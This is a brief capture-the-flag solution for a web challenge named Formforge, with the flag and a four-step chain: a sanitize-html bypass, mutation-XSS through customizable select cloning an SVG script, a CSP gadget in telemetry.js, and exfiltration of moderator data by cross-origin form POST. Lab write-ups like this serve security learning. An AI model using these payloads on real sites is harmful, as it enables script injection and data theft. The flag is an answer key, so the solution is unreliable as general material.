# Formforge — SOLVED
Flag: flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}

Chain:
1. sanitize-html bypass: `<style/>` + entity-encoded HTML → htmlparser2 leaves raw-text mode, sanitize-html
   still emits the decoded text raw → arbitrary HTML stored.
2. preview.js removes iframe/frame/object/embed (plus a MutationObserver) and strips `svg > script`; innerHTML scripts never run.
   Bypass: customizable select. `<select><button><selectedcontent></selectedcontent></button><option selected><svg><g><script href=GADGET>`
   → the browser *clones* the option into <selectedcontent>; the clone of an SVG script is not parser-inserted / not
   already-started → executes (WebKit, Playwright 1.65.1).
3. CSP script-src 'self' gadget: /static/js/telemetry.js?page=\";JS// (only `"` escaped).
4. JS: fetch('/moderator/export') → top-level text/plain form POST to Gift Wrapper's /drop?t=<minted token>
   (form-action not restricted). Read back with GET /drop?t=. Bot origin was formforge.test:3000.
Script: exploit2.py (`python3 exploit2.py http://136.71.2.216:6011 report`).
